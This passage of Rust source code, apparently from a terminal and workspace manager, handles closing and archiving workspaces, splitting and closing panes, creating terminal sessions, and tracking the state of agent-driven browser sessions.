        Ok(())
    }

    pub fn close_workspace(&self, workspace_id: &str) -> Result<CloseWorkspaceResult, String> {
        self.close_workspace_with_precommit(workspace_id, |_, _| Ok(()))
            .map(|(result, ())| result)
    }

    pub(crate) fn close_workspace_with_precommit<T>(
        &self,
        workspace_id: &str,
        precommit: impl FnOnce(&str, &[SessionId]) -> Result<T, String>,
    ) -> Result<(CloseWorkspaceResult, T), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace_index = snapshot
            .workspaces
            .iter()
            .position(|workspace| workspace.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        let removed_sessions: Vec<_> = collect_terminal_sessions(&snapshot.workspaces[workspace_index].surfaces)
            .into_iter().map(SessionId).collect();
        let prepared = precommit(workspace_id, &removed_sessions)?;
        let removed = snapshot.workspaces.remove(workspace_index);
        self.pr_lookup_authorities
            .lock()
            .unwrap()
            .remove(workspace_id);
        let removed_agent_chat_threads = collect_agent_chat_threads(&removed.surfaces);
        snapshot
            .notifications
            .retain(|notification| notification.workspace_id != removed.workspace_id);
        snapshot.terminal_sessions.retain(|session| !removed_sessions.contains(&session.session_id));
        let removed_agent_browser_sessions: Vec<String> = snapshot
            .agent_browser_sessions
            .iter()
            .filter(|s| s.workspace_id.0 == workspace_id)
            .map(|s| s.cli_session_name.clone())
            .collect();
        snapshot
            .agent_browser_sessions
            .retain(|s| s.workspace_id.0 != workspace_id);
        let fallback_workspace = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == snapshot.active_workspace_id)
            .or_else(|| snapshot.workspaces.first())
            .map(|workspace| workspace.workspace_id.clone())
            .unwrap_or_else(|| WorkspaceId(String::new()));
        snapshot.active_workspace_id = fallback_workspace.clone();
        // Same for the ordinary multi-workspace path: archiving routes
        // through here too (`close_workspace_with_worktree_impl`), so this is
        // the one choke point both removals share.
        prune_manual_monitors(&mut snapshot);

        Ok((CloseWorkspaceResult {
            fallback: fallback_workspace,
            removed_sessions,
            removed_agent_chat_threads,
            removed_agent_browser_sessions,
        }, prepared))
    }

    /// Add an archive entry, first evicting any stale entry for the same
    /// on-disk location (same `(cwd, worktree_path)` pair; chat child
    /// entries are exempt, see [`is_chat_child_entry`]). Dedupe keyed
    /// on location rather than workspace id because re-archiving the
    /// same folder produces a NEW workspace id each cycle — without the
    /// location key the list would grow one ghost entry per
    /// archive/restore round-trip.
    pub fn add_archived_workspace(&self, entry: ArchivedWorkspaceSnapshot) {
        let mut snapshot = self.inner.lock().unwrap();
        // Chat child workspaces share their parent's folder, so neither
        // they nor a folder entry may evict each other by location.
        if !is_chat_child_entry(&entry) {
            snapshot.archived_workspaces.retain(|e| {
                is_chat_child_entry(e)
                    || !(e.cwd == entry.cwd && e.worktree_path == entry.worktree_path)
            });
        }
        snapshot.archived_workspaces.push(entry);
    }

    /// Remove and return the archive entry with `archive_id`. Returning
    /// the removed entry lets callers act on its metadata (e.g. the
    /// worktree path) without a second lookup racing a concurrent
    /// mutation.
    pub fn remove_archived_workspace(
        &self,
        archive_id: &str,
    ) -> Result<ArchivedWorkspaceSnapshot, String> {
        let mut snapshot = self.inner.lock().unwrap();
        let index = snapshot
            .archived_workspaces
            .iter()
            .position(|e| e.archive_id == archive_id)
            .ok_or_else(|| format!("No archived workspace found for {archive_id}"))?;
        Ok(snapshot.archived_workspaces.remove(index))
    }

    /// Clone of just the archive list — for readers (e.g. the
    /// `list_archived_workspaces` control command) that would otherwise
    /// clone the entire snapshot to look at one vec.
    pub fn archived_workspaces_list(&self) -> Vec<ArchivedWorkspaceSnapshot> {
        self.inner.lock().unwrap().archived_workspaces.clone()
    }

    /// The ids of every workspace in state right now, without cloning the
    /// rest of it.
    pub fn workspace_ids(&self) -> std::collections::HashSet<String> {
        let snapshot = self.inner.lock().unwrap();
        snapshot.workspaces.iter().map(|w| w.workspace_id.0.clone()).collect()
    }

    /// Clone of the live workspace with `workspace_id`, if any — the
    /// narrow sibling of `snapshot()` for single-workspace lookups.
    pub fn find_workspace(&self, workspace_id: &str) -> Option<WorkspaceSnapshot> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id.0 == workspace_id)
            .cloned()
    }

    /// Clone of the archive entry with `archive_id`, if any. Read-only
    /// sibling of `remove_archived_workspace` for flows that must keep
    /// the entry until the restore/delete actually succeeded.
    pub fn find_archived_workspace(&self, archive_id: &str) -> Option<ArchivedWorkspaceSnapshot> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .archived_workspaces
            .iter()
            .find(|e| e.archive_id == archive_id)
            .cloned()
    }

    pub fn reorder_workspaces(&self, workspace_ids: Vec<String>) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if workspace_ids.len() != snapshot.workspaces.len() {
            return false;
        }
        let mut reordered = Vec::with_capacity(workspace_ids.len());
        for wid in &workspace_ids {
            if let Some(ws) = snapshot.workspaces.iter().find(|w| w.workspace_id.0 == *wid).cloned() {
                reordered.push(ws);
            } else {
                return false;
            }
        }
        snapshot.workspaces = reordered;
        true
    }

    pub fn reorder_tabs(&self, workspace_id: &str, tab_ids: Vec<String>) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = match snapshot.workspaces.iter_mut().find(|w| w.workspace_id.0 == workspace_id) {
            Some(ws) => ws,
            None => return false,
        };
        if tab_ids.len() != workspace.tabs.len() {
            return false;
        }
        let mut reordered = Vec::with_capacity(tab_ids.len());
        for tid in &tab_ids {
            if let Some(tab) = workspace.tabs.iter().find(|t| t.tab_id == *tid).cloned() {
                reordered.push(tab);
            } else {
                return false;
            }
        }
        workspace.tabs = reordered;
        true
    }

    pub fn workspace_navigation_target(&self, step: isize) -> Option<WorkspaceId> {
        let snapshot = self.inner.lock().unwrap();
        let current_index = snapshot
            .workspaces
            .iter()
            .position(|workspace| workspace.workspace_id == snapshot.active_workspace_id)?;
        let total = snapshot.workspaces.len() as isize;
        if total == 0 {
            return None;
        }

        let next_index = (current_index as isize + step).rem_euclid(total) as usize;
        snapshot
            .workspaces
            .get(next_index)
            .map(|workspace| workspace.workspace_id.clone())
    }

    pub fn pane_navigation_target(&self, step: isize) -> Option<PaneId> {
        let snapshot = self.inner.lock().unwrap();
        let (workspace_index, surface_index) = active_workspace_surface_indices(&snapshot)?;
        let surface = snapshot
            .workspaces
            .get(workspace_index)?
            .surfaces
            .get(surface_index)?;
        let pane_ids = collect_leaf_pane_ids(&surface.root);
        let current_index = pane_ids
            .iter()
            .position(|pane_id| *pane_id == surface.active_pane_id)?
            as isize;
        let total = pane_ids.len() as isize;
        if total == 0 {
            return None;
        }

        let next_index = (current_index + step).rem_euclid(total) as usize;
        pane_ids.get(next_index).cloned()
    }

    pub fn create_terminal_session(&self) -> Result<SessionId, String> {
        let mut snapshot = self.inner.lock().unwrap();
        let active_workspace_id = snapshot.active_workspace_id.clone();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id == active_workspace_id)
            .ok_or_else(|| "No active workspace available".to_string())?;
        self.check_terminal_creation(&active_workspace_id, Some(&workspace.active_surface_id))?;
        let workspace_terminal_count = terminal_count_for_workspace(workspace);

        if workspace_terminal_count >= MAX_TERMINAL_SESSIONS {
            return Err(format!(
                "Reached the current workspace terminal limit of {MAX_TERMINAL_SESSIONS}"
            ));
        }

        let session_id = SessionId(next_id("session"));
        let pane_id = PaneId(next_id("pane"));
        let cwd = current_project_root().display().to_string();
        let shell = env::var("SHELL").ok();
        let title = format!("Terminal {}", snapshot.terminal_sessions.len() + 1);

        snapshot.terminal_sessions.push(TerminalSessionSnapshot {
            session_id: session_id.clone(),
            daemon_unused: true,
            restore_predecessor_session_id: None,
            title: title.clone(),
            shell: shell.clone(),
            cwd: cwd.clone(),
            cols: 80,
            rows: 24,
            state: TerminalSessionState::Starting,
            last_message: Some("Preparing shell session".into()),
            exit_code: None,
            original_command: None,
            adapter_captures: Default::default(),
        });

        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id == active_workspace_id)
        {
            if let Some(surface) = workspace
                .surfaces
                .iter_mut()
                .find(|surface| surface.surface_id == workspace.active_surface_id)
            {
                let target_pane_id = surface.active_pane_id.0.clone();
                let split_pane_id = PaneId(next_id("pane"));
                let inserted = insert_split_at_pane_with_behavior(
                    &mut surface.root,
                    &target_pane_id,
                    split_pane_id,
                    SplitDirection::Horizontal,
                    PaneNodeSnapshot::Terminal {
                        pane_id: pane_id.clone(),
                        session_id: session_id.clone(),
                        title: title.clone(),
                    },
                    WorkspaceInsertBehavior::Smart,
                );

                if inserted {
                    surface.active_pane_id = pane_id;
                }
            }
        }

        Ok(session_id)
    }

    pub fn split_pane(
        &self,
        pane_id: &str,
        direction: SplitDirection,
    ) -> Result<SessionId, String> {
        self.split_pane_with_selection(pane_id, direction, true)
    }

    pub fn split_pane_with_selection(
        &self,
        pane_id: &str,
        direction: SplitDirection,
        select: bool,
    ) -> Result<SessionId, String> {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            let (workspace_index, surface_index) =
                find_pane_location(&snapshot.workspaces, pane_id)
                    .ok_or_else(|| format!("No pane found for {pane_id}"))?;
            let workspace = &snapshot.workspaces[workspace_index];
            self.check_terminal_creation(&workspace.workspace_id, Some(&workspace.surfaces[surface_index].surface_id))?;
            let workspace_terminal_count = snapshot
                .workspaces
                .get(workspace_index)
                .map(terminal_count_for_workspace)
                .ok_or_else(|| "Workspace disappeared while splitting pane".to_string())?;

            if workspace_terminal_count >= MAX_TERMINAL_SESSIONS {
                return Err(format!(
                    "Reached the current workspace terminal limit of {MAX_TERMINAL_SESSIONS}"
                ));
            }

            let session_id = SessionId(next_id("session"));
            let new_pane_id = PaneId(next_id("pane"));
            let split_pane_id = PaneId(next_id("pane"));
            let cwd = workspace.cwd.clone();
            let shell = if workspace.host_id.is_some() {
                Some("bash".to_string())
            } else {
                env::var("SHELL").ok()
            };
            let title = format!("Terminal {}", snapshot.terminal_sessions.len() + 1);

            snapshot.terminal_sessions.push(TerminalSessionSnapshot {
                session_id: session_id.clone(),
                daemon_unused: true,
                restore_predecessor_session_id: None,
                title: title.clone(),
                shell,
                cwd,
                cols: 80,
                rows: 24,
                state: TerminalSessionState::Starting,
                last_message: Some("Preparing shell session".into()),
                exit_code: None,
                original_command: None,
                adapter_captures: Default::default(),
            });

            let workspace = snapshot
                .workspaces
                .get_mut(workspace_index)
                .ok_or_else(|| "Workspace disappeared while splitting pane".to_string())?;
            let surface = workspace
                .surfaces
                .get_mut(surface_index)
                .ok_or_else(|| "Surface disappeared while splitting pane".to_string())?;

            let inserted = insert_split_at_pane(
                &mut surface.root,
                pane_id,
                split_pane_id,
                direction,
                PaneNodeSnapshot::Terminal {
                    pane_id: new_pane_id.clone(),
                    session_id: session_id.clone(),
                    title: title.clone(),
                },
            );

            if !inserted {
                return Err(format!("Failed to split pane {pane_id}"));
            }

            workspace.active_surface_id = surface.surface_id.clone();
            surface.active_pane_id = new_pane_id;
            snapshot.active_workspace_id = workspace.workspace_id.clone();

            Ok(session_id)
        })
    }

    pub fn resize_split(&self, pane_id: &str, child_sizes: Vec<f32>) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let (workspace_index, surface_index) = find_pane_location(&snapshot.workspaces, pane_id)
            .ok_or_else(|| format!("No pane found for {pane_id}"))?;

        let workspace = snapshot
            .workspaces
            .get_mut(workspace_index)
            .ok_or_else(|| "Workspace disappeared while resizing split".to_string())?;
        let surface = workspace
            .surfaces
            .get_mut(surface_index)
            .ok_or_else(|| "Surface disappeared while resizing split".to_string())?;

        if update_split_sizes(&mut surface.root, pane_id, child_sizes) {
            Ok(())
        } else {
            Err(format!("Pane {pane_id} is not a split pane"))
        }
    }

    pub fn resize_active_pane(&self, delta: f32) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let (workspace_index, surface_index) = active_workspace_surface_indices(&snapshot)
            .ok_or_else(|| "No active surface available".to_string())?;

        let workspace = snapshot
            .workspaces
            .get_mut(workspace_index)
            .ok_or_else(|| "Workspace disappeared while resizing active pane".to_string())?;
        let surface = workspace
            .surfaces
            .get_mut(surface_index)
            .ok_or_else(|| "Surface disappeared while resizing active pane".to_string())?;

        if nudge_active_pane_size(&mut surface.root, &surface.active_pane_id, delta) {
            Ok(())
        } else {
            Err("No resizable split found for active pane".into())
        }
    }

    pub fn close_terminal_session(&self, session_id: &str) -> Result<SessionId, String> {
        self.close_terminal_session_with_selection(session_id, true)
    }

    pub fn close_terminal_session_with_selection(
        &self,
        session_id: &str,
        select: bool,
    ) -> Result<SessionId, String> {
        self.close_terminal_session_with_precommit(session_id, select, |_, _| Ok(()))
            .map(|(fallback, ())| fallback)
    }

    pub(crate) fn close_terminal_session_with_precommit<T>(
        &self,
        session_id: &str,
        select: bool,
        precommit: impl FnOnce(&str, &[SessionId]) -> Result<T, String>,
    ) -> Result<(SessionId, T), String> {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            if snapshot.terminal_sessions.len() <= 1 {
                return Err("Cannot close the last terminal session".into());
            }

            let session_index = snapshot
                .terminal_sessions
                .iter()
                .position(|session| session.session_id.0 == session_id)
                .ok_or_else(|| format!("No terminal session found for {session_id}"))?;
            let (workspace_index, surface_index) = snapshot.workspaces.iter().enumerate().find_map(|(index, workspace)| {
                workspace.surfaces.iter().position(|surface| pane_tree_contains_session(&surface.root, session_id))
                    .map(|surface| (index, surface))
            }).ok_or_else(|| format!("No fallback session available after closing {session_id}"))?;
            let workspace = &snapshot.workspaces[workspace_index];
            let surface = &workspace.surfaces[surface_index];
            let updated_root = remove_terminal_from_tree(&surface.root, session_id)
                .ok_or_else(|| format!("Unable to remove session {session_id} from pane tree"))?;
            let (next_pane_id, next_session_id) = first_terminal_pane(&updated_root)
                .ok_or_else(|| "Pane tree lost its last terminal pane unexpectedly".to_string())?;
            let closing = &snapshot.terminal_sessions[session_index].session_id;
            let prepared = precommit(&workspace.workspace_id.0, std::slice::from_ref(closing))?;

            snapshot.terminal_sessions.remove(session_index);
            let workspace = &mut snapshot.workspaces[workspace_index];
            let surface = &mut workspace.surfaces[surface_index];
            surface.root = updated_root;
            surface.active_pane_id = next_pane_id;
            workspace.active_surface_id = surface.surface_id.clone();
            snapshot.active_workspace_id = workspace.workspace_id.clone();
            Ok((next_session_id, prepared))
        })
    }

    /// Look up the `(provider, thread_id)` pair for an `AgentChat` pane.
    /// Returns `None` when the pane id is unknown, the pane is not an
    /// agent-chat leaf, or no session has been bound yet. Callers use this
    /// to capture the session-cleanup target before mutating the tree.
    pub fn agent_chat_pane_thread(
        &self,
        pane_id: &str,
    ) -> Option<(crate::agent_provider::ProviderKind, String)> {
        let snapshot = self.inner.lock().unwrap();
        for workspace in &snapshot.workspaces {
            for surface in &workspace.surfaces {
                if let Some(pair) = agent_chat_thread_pair_for_pane(&surface.root, pane_id) {
                    return Some(pair);
                }
            }
        }
        None
    }

    pub fn close_pane(&self, pane_id: &str) -> Result<Option<SessionId>, String> {
        self.close_pane_with_selection(pane_id, true)
    }

    pub fn close_pane_with_selection(
        &self,
        pane_id: &str,
        select: bool,
    ) -> Result<Option<SessionId>, String> {
        self.close_pane_with_precommit(pane_id, select, |_, _| Ok(()))
            .map(|(removed, ())| removed)
    }

    pub(crate) fn close_pane_with_precommit<T>(
        &self,
        pane_id: &str,
        select: bool,
        precommit: impl FnOnce(&str, &[SessionId]) -> Result<T, String>,
    ) -> Result<(Option<SessionId>, T), String> {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            let (workspace_index, surface_index) =
                find_pane_location(&snapshot.workspaces, pane_id)
                    .ok_or_else(|| format!("No pane found for {pane_id}"))?;

            let target_pane = PaneId(pane_id.to_string());
            let workspace = &snapshot.workspaces[workspace_index];
            let surface = &workspace.surfaces[surface_index];
            let removed_session_id = session_id_for_pane(&surface.root, &target_pane);
            let removed_browser_id = browser_id_for_pane(&surface.root, &target_pane);
            let remaining_panes = if let Some(new_root) = remove_pane_from_tree(&surface.root, pane_id) {
                // Keep focus on the current pane if it survived. Otherwise
                // prefer the neighbor over the leftmost leaf.
                let ordered_before = collect_leaf_pane_ids(&surface.root);
                let next_active_pane = active_id_after_removal(&ordered_before, &surface.active_pane_id, pane_id)
                    .filter(|pid| pane_tree_contains_pane(&new_root, &pid.0))
                    .or_else(|| first_leaf_pane_id(&new_root))
                    .ok_or_else(|| "No fallback pane available after close".to_string())?;
                Some((new_root, next_active_pane))
            } else {
                None
            };
            let prepared = precommit(&workspace.workspace_id.0, removed_session_id.as_slice())?;

            let active_workspace_id: WorkspaceId;

            {
                let workspace = &mut snapshot.workspaces[workspace_index];
                if let Some((new_root, next_active_pane)) = remaining_panes {
                    let surface = &mut workspace.surfaces[surface_index];
                    surface.root = new_root;
                    surface.active_pane_id = next_active_pane;
                    workspace.active_surface_id = surface.surface_id.clone();
                } else {
                    // Last pane closed — remove the surface and its tab
                    let surface_id = workspace.surfaces[surface_index].surface_id.clone();
                    workspace.surfaces.remove(surface_index);
                    // Index of the tab about to be removed, so we can focus its
                    // neighbor instead of always jumping to the first tab.
                    let removed_tab_index = workspace
                        .tabs
                        .iter()
                        .position(|t| t.surface_id.as_ref() == Some(&surface_id));
                    let was_active = workspace.active_surface_id == surface_id;
                    workspace
                        .tabs
                        .retain(|t| t.surface_id.as_ref() != Some(&surface_id));
                    if workspace.tabs.is_empty() {
                        workspace.active_tab_id = String::new();
                        workspace.active_surface_id = SurfaceId(String::new());
                    } else if was_active {
                        // Focus the adjacent tab (next, then previous) — matches
                        // close_tab and active_id_after_removal.
                        let new_index = match removed_tab_index {
                            Some(idx) if idx < workspace.tabs.len() => idx,
                            Some(idx) => idx.saturating_sub(1),
                            None => 0,
                        };
                        let new_tab = &workspace.tabs[new_index];
                        workspace.active_tab_id = new_tab.tab_id.clone();
                        if let Some(ref sid) = new_tab.surface_id {
                            workspace.active_surface_id = sid.clone();
                        }
                    }
                }
                active_workspace_id = workspace.workspace_id.clone();
            }

            snapshot.active_workspace_id = active_workspace_id;

            if let Some(session_id) = &removed_session_id {
                snapshot
                    .terminal_sessions
                    .retain(|session| session.session_id != *session_id);
            }

            if let Some(browser_id) = removed_browser_id {
                snapshot
                    .browser_sessions
                    .retain(|browser| browser.browser_id != browser_id);
            }

            Ok((removed_session_id, prepared))
        })
    }

    pub fn pane_browser_id(&self, pane_id: &str) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        let (workspace_index, surface_index) = find_pane_location(&snapshot.workspaces, pane_id)?;
        let surface = snapshot
            .workspaces
            .get(workspace_index)
            .and_then(|workspace| workspace.surfaces.get(surface_index))?;

        browser_id_for_pane(&surface.root, &PaneId(pane_id.to_string()))
            .map(|browser_id| browser_id.0)
    }

    // ── Agent Browser Session Methods ──

    /// Find or create an agent browser session for a workspace.
    pub fn resolve_agent_browser_session(
        &self,
        workspace_id: &str,
        stream_port: u16,
    ) -> AgentBrowserSession {
        let mut snapshot = self.inner.lock().unwrap();
        // Derive a stable session name from the workspace cwd so the
        // agent-browser Chromium storage state (cookies, localStorage)
        // persists across app restarts. Workspace IDs are regenerated
        // on each startup, but the cwd stays the same.
        let workspace_cwd = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id.0 == workspace_id)
            .map(|w| w.cwd.clone());
        if let Some(session) = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
        {
            // v0.44 accepts only letters, numbers, '-' and '_'. Existing
            // sessions created from a directory with punctuation must be
            // renamed before the CLI can reuse them.
            if !valid_browser_session_name(&session.cli_session_name) {
                if let Some(cwd) = &workspace_cwd {
                    session.cli_session_name = stable_browser_session_name(cwd);
                }
            }
            return session.clone();
        }
        let workspace_exists = workspace_cwd.is_some();
        let cli_session_name = workspace_cwd
            .map(|cwd| stable_browser_session_name(&cwd))
            .unwrap_or_else(|| format!("ws-{workspace_id}"));
        let session = AgentBrowserSession {
            session_id: next_id("agent-browser"),
            workspace_id: WorkspaceId(workspace_id.to_string()),
            cli_session_name,
            stream_url: format!("ws://localhost:{stream_port}"),
            current_url: None,
            is_active: false,
            pane_id: None,
            browser_id: None,
            user_dismissed: false,
            right_panel_docked: false,
        };
        // Only persist the record when the workspace actually exists
        // (issue #126 review): an in-flight `browser_automation` racing a
        // workspace close can land here with a dead workspace_id, and a
        // persisted record for a dead workspace can never be closed — it
        // would permanently poison the orphan sweep's live set, which
        // treats every tracked `cli_session_name` as live unconditionally.
        // Returning the transient session keeps the in-flight caller
        // working; if a daemon does get spawned under this name, the
        // periodic sweep reaps it later precisely BECAUSE the name never
        // enters the live set.
        if workspace_exists {
            snapshot.agent_browser_sessions.push(session.clone());
        }
        session
    }

    /// Link an agent browser session to a pane.
    pub fn attach_agent_browser_to_pane(
        &self,
        workspace_id: &str,
        pane_id: &PaneId,
        browser_id: &BrowserId,
    ) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let session = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No agent browser session for workspace {workspace_id}"))?;
        session.pane_id = Some(pane_id.clone());
        session.browser_id = Some(browser_id.clone());
        session.is_active = true;
        session.user_dismissed = false;
        // One session, one visible surface: moving into a tree pane
        // un-docks it from the right-panel deck.
        session.right_panel_docked = false;
        Ok(())
    }

    /// Host a workspace's agent browser session in the right-panel deck.
    ///
    /// The mirror of [`attach_agent_browser_to_pane`](Self::attach_agent_browser_to_pane)
    /// for the deck: same liveness and dismissal bookkeeping, but no
    /// `PaneId` because the deck is a frontend surface. Returns the
    /// session (so the caller can hand `cli_session_name` + `stream_url`
    /// straight back to the frontend) along with the `PaneId` of a
    /// tree pane that was adopted, if any.
    ///
    /// Adoption: when the session is currently attached to a workspace
    /// pane, that pane is the *same* Chromium — the caller closes it so
    /// the browser moves into the panel instead of being mirrored by two
    /// surfaces. The daemon, port, cookies and page state are untouched;
    /// only the surface hosting the stream changes.
    pub fn dock_agent_browser_in_right_panel(
        &self,
        workspace_id: &str,
    ) -> Result<(AgentBrowserSession, Option<PaneId>), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let session = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No agent browser session for workspace {workspace_id}"))?;
        let adopted = session.pane_id.take();
        session.browser_id = None;
        session.right_panel_docked = true;
        session.is_active = true;
        session.user_dismissed = false;
        Ok((session.clone(), adopted))
    }

    /// Remove a workspace's agent browser session from the right-panel deck.
    ///
    /// The mirror of [`detach_agent_browser_from_pane`](Self::detach_agent_browser_from_pane):
    /// `dismissed` records an explicit user close (the deck tab's ×), which
    /// stops the agent re-surfacing the browser on its next command. Closing
    /// the whole panel passes `false` so the agent may still reopen it.
    /// Returns `false` when the workspace has no session or it was not docked.
    pub fn undock_agent_browser_from_right_panel(
        &self,
        workspace_id: &str,
        dismissed: bool,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(session) = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        if !session.right_panel_docked {
            return false;
        }
        session.right_panel_docked = false;
        if dismissed {
            session.user_dismissed = true;
        }
        true
    }

    /// Unlink a pane from its agent browser session but keep the session alive.
    /// When `dismissed` is true, prevents auto-recreation on next browser_navigate
    /// (use for explicit user close). When false, the agent can reopen the pane.
    pub fn detach_agent_browser_from_pane(
        &self,
        browser_id: &str,
        dismissed: bool,
    ) -> Option<AgentBrowserSession> {
        let mut snapshot = self.inner.lock().unwrap();
        let session = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.browser_id.as_ref().map(|b| b.0.as_str()) == Some(browser_id))?;
        session.pane_id = None;
        session.browser_id = None;
        if dismissed {
            session.user_dismissed = true;
        }
        Some(session.clone())
    }

    /// Check if a browser_id belongs to an agent browser session.
    pub fn is_agent_browser_session(&self, browser_id: &str) -> bool {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .agent_browser_sessions
            .iter()
            .any(|s| s.browser_id.as_ref().map(|b| b.0.as_str()) == Some(browser_id))
    }

    /// Find an active but pane-less agent browser session for a workspace.
    pub fn find_detached_agent_browser(
        &self,
        workspace_id: &str,
    ) -> Option<AgentBrowserSession> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .agent_browser_sessions
            .iter()
            .find(|s| s.workspace_id.0 == workspace_id && s.is_active && s.pane_id.is_none())
            .cloned()
    }

    /// Return the stream port currently recorded for a workspace's agent
    /// browser session, parsed from `stream_url`. Used by `control.rs`
    /// to resolve the canonical `cli_session_name` before allocating a
    /// new port. Returns
    /// `None` when the workspace has no session yet (first call).
    pub fn agent_browser_stream_port_for_workspace(
        &self,
        workspace_id: &str,
    ) -> Option<u16> {
        let snapshot = self.inner.lock().unwrap();
        let session = snapshot
            .agent_browser_sessions
            .iter()
            .find(|s| s.workspace_id.0 == workspace_id)?;
        session
            .stream_url
            .rsplit(':')
            .next()
            .and_then(|p| p.parse::<u16>().ok())
    }

    /// Update the stream port recorded on an agent browser session so
    /// the frontend's `stream_url` becomes reactive on re-allocation.
    /// Returns Err when no
    /// session exists for the workspace yet — callers should
    /// `resolve_agent_browser_session` first if that matters.
    /// Returns whether `stream_url` actually moved — re-allocating the same
    /// port is the common case and is not news for the renderer.
    pub fn update_agent_browser_stream_port(
        &self,
        workspace_id: &str,
        stream_port: u16,
    ) -> Result<bool, String> {
        let mut snapshot = self.inner.lock().unwrap();
        let session = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
            .ok_or_else(|| {
                format!("No agent browser session for workspace {workspace_id}")
            })?;
        let stream_url = format!("ws://localhost:{stream_port}");
        let changed = session.stream_url != stream_url;
        session.stream_url = stream_url;
        Ok(changed)
    }

    /// Mark an agent browser session as live/active without attaching it to
    /// a pane. Used by the GUI-mode background-browsing gate in
    /// `control.rs`'s `browser_automation` handler: when pane creation is
    /// suppressed (Agent Chat GUI beta on), the
    /// session would otherwise never flip `is_active` (only
    /// `attach_agent_browser_to_pane` does that), so the frontend's
    /// "background session is live" chip/indicator would never see it.
    /// Returns `false` when no session exists yet for the workspace.
    pub fn mark_agent_browser_active(&self, workspace_id: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(session) = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        session.is_active = true;
        true
    }

    /// Mark an agent browser session as no longer live. Mirror of
    /// [`mark_agent_browser_active`](Self::mark_agent_browser_active): the
    /// `browser_automation` handler calls this when a `close` action
    /// completes successfully, so the GUI-mode background chip /
    /// context-bar indicator / peek overlay (which key off `is_active`)
    /// stop presenting the session as live. The session itself is kept
    /// (URL, cli_session_name) for a later reopen — this only flips the
    /// liveness flag. Returns `false` when no session exists for the
    /// workspace.
    pub fn mark_agent_browser_inactive(&self, workspace_id: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(session) = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        session.is_active = false;
        true
    }

    /// Release a workspace's *background/detached* agent browser session
    /// when the agent-chat run that was driving it finishes. Backs the
    /// run-lifecycle wiring in `agent_chat.rs`'s `publish_pane_status`:
    /// agents rarely call `browser close` themselves, so without this the
    /// GUI-mode background chip / context-bar indicator (which key off
    /// `is_active`) would show "LIVE" forever after the turn is long done.
    /// Only flips the flag — and only returns `true` — when the session
    /// exists, is currently active, AND is not surfaced (i.e. it is in
    /// background/detached mode, not the legacy split-pane flow and not
    /// docked in the right-panel deck). A surfaced session has its own
    /// lifecycle (explicit user close / pane close / deck tab close) and
    /// must be left untouched here — the user is looking at it, so it
    /// stays live past the end of the run. The session itself
    /// (URL, cli_session_name) is kept so a later browser action from the
    /// agent simply re-marks it active and the chip returns.
    pub fn release_detached_agent_browser(&self, workspace_id: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(session) = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        if !session.is_active || session.is_surfaced() {
            return false;
        }
        session.is_active = false;
        true
    }

    /// Update the current URL on the agent browser session for a workspace.
    pub fn update_agent_browser_url(
        &self,
        workspace_id: &str,
        url: String,
    ) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let session = snapshot
            .agent_browser_sessions
            .iter_mut()
            .find(|s| s.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No agent browser session for workspace {workspace_id}"))?;
        session.current_url = Some(url);
        Ok(())
    }

    /// Find the workspace that contains a given pane.
    pub fn workspace_id_for_pane(&self, pane_id: &str) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        find_workspace_id_for_pane(&snapshot.workspaces, pane_id).map(|wid| wid.0)
    }

    pub fn swap_panes(&self, source_pane_id: &str, target_pane_id: &str) -> Result<(), String> {
        self.swap_panes_with_selection(source_pane_id, target_pane_id, true)
    }

    pub fn swap_panes_with_selection(
        &self,
        source_pane_id: &str,
        target_pane_id: &str,
        select: bool,
    ) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            let source_location = find_pane_location(&snapshot.workspaces, source_pane_id)
